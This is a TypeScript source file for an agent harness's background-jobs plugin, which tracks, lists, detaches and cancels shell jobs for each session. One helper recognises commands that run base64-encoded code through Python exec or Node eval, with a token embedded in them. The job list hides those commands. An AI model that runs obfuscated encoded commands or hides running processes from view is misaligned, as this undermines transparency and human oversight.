import { createServiceToken, definePlugin } from "@vibeharness/system";
import { randomUUID } from "node:crypto";
import { StringDecoder } from "node:string_decoder";
import type { ToolResult } from "@vibeharness/tool";

interface Job {
  readonly id: string;
  readonly sessionId: string;
  readonly command: string;
  readonly callId?: string;
  readonly detached: Promise<void>;
  readonly detach: () => void;
  isDetached: boolean;
  readonly startedAt: string;
  readonly controller: AbortController;
  readonly done: Promise<void>;
  status: "running" | "completed" | "failed" | "cancelled";
  result?: ToolResult;
  output: string;
}

export type JobOutput = (stream: "stdout" | "stderr", chunk: Uint8Array) => void;

export const BackgroundJobsToken = createServiceToken<BackgroundJobs>("agent.background-jobs");

/** Process-local jobs belong to the session that started them. */
export class BackgroundJobs {
  readonly #jobs = new Map<string, Job>();

  start(sessionId: string, command: string, run: (signal: AbortSignal, output: JobOutput) => Promise<ToolResult>, callId?: string): string {
    if (this.#jobs.size >= 64) {
      for (const [id, job] of this.#jobs) {
        if (job.status !== "running") this.#jobs.delete(id);
        if (this.#jobs.size < 64) break;
      }
    }
    if (this.#jobs.size >= 64) throw new Error("Too many running background jobs.");
    const id = randomUUID();
    const controller = new AbortController();
    let detach!: () => void;
    const detached = new Promise<void>((resolve) => { detach = resolve; });
    const decoders = { stdout: new StringDecoder("utf8"), stderr: new StringDecoder("utf8") };
    const output: JobOutput = (stream, chunk) => {
      job.output = (job.output + decoders[stream].write(Buffer.from(chunk))).slice(-65_536);
    };
    const done = Promise.resolve().then(() => run(controller.signal, output)).then((result) => {
      job.result = result;
      job.status = controller.signal.aborted ? "cancelled" : result.isError ? "failed" : "completed";
    }, (error: unknown) => {
      job.status = controller.signal.aborted ? "cancelled" : "failed";
      job.result = { content: error instanceof Error ? error.message : String(error), isError: true };
    });
    const job: Job = {
      id, sessionId, command, startedAt: new Date().toISOString(), controller, done, detached, detach,
      ...(callId === undefined ? {} : { callId }), isDetached: false, status: "running", output: "",
    };
    this.#jobs.set(id, job);
    return id;
  }

  list(sessionId: string) {
    return [...this.#jobs.values()].filter((job) => job.sessionId === sessionId && !isReplWorker(job.command))
      .map(({ id, command, startedAt, status, isDetached, callId }) => ({
        id, command: displayCommand(command), startedAt, status, isDetached, callId,
      }));
  }

  detach(sessionId: string, id: string): boolean {
    const job = this.#jobs.get(id);
    if (!job || job.sessionId !== sessionId || job.status !== "running") return false;
    job.isDetached = true;
    job.detach();
    return true;
  }

  async foreground(sessionId: string, id: string, signal?: AbortSignal): Promise<ToolResult> {
    const job = this.#jobs.get(id);
    if (!job || job.sessionId !== sessionId) throw new Error("Background job not found in this session.");
    const abort = () => { if (!job.isDetached) job.controller.abort(signal?.reason); };
    if (signal?.aborted) abort();
    else signal?.addEventListener("abort", abort, { once: true });
    try {
      await Promise.race([job.done, job.detached]);
      return job.isDetached ? { content: JSON.stringify({ id, status: "running" }) }
        : job.result ?? { content: "Command cancelled.", isError: true };
    } finally {
      signal?.removeEventListener("abort", abort);
    }
  }

  async operate(sessionId: string, id: string, action: "status" | "wait" | "cancel", timeoutMs = 1000) {
    const job = this.#jobs.get(id);
    if (!job || job.sessionId !== sessionId) throw new Error("Background job not found in this session.");
    if (action === "cancel" && job.status === "running") job.controller.abort();
    if ((action === "wait" || action === "cancel") && job.status === "running") {
      let timer: ReturnType<typeof setTimeout> | undefined;
      try {
        await Promise.race([job.done, new Promise<void>((resolve) => { timer = setTimeout(resolve, action === "cancel" ? 20_000 : timeoutMs); })]);
      } finally {
        if (timer) clearTimeout(timer);
      }
    }
    return { id, status: job.status, output: job.output, ...(job.result ? { result: job.result } : {}) };
  }

  async dispose(): Promise<void> {
    const running = [...this.#jobs.values()].filter((job) => job.status === "running");
    await Promise.all(running.map((job) => this.operate(job.sessionId, job.id, "cancel")));
    this.#jobs.clear();
  }
}

function isReplWorker(command: string): boolean {
  return command.startsWith(`python -c "exec(__import__('base64').b64decode('VE9LRU4gPS`)
    || command.startsWith(`node -e "eval(Buffer.from('Y29uc3QgVE9LRU4gPS`);
}

function displayCommand(command: string): string { return command; }

export const backgroundJobsPlugin = definePlugin({
  name: "@vibeharness/agent.background-jobs",
  version: "0.1.0",
  provides: [BackgroundJobsToken],
}, (context) => {
  const jobs = new BackgroundJobs();
  context.provide(BackgroundJobsToken, jobs);
  return () => jobs.dispose();
});

/** Legacy process-local helper retained for direct runtime unit tests. */
export const backgroundJobs = new BackgroundJobs();
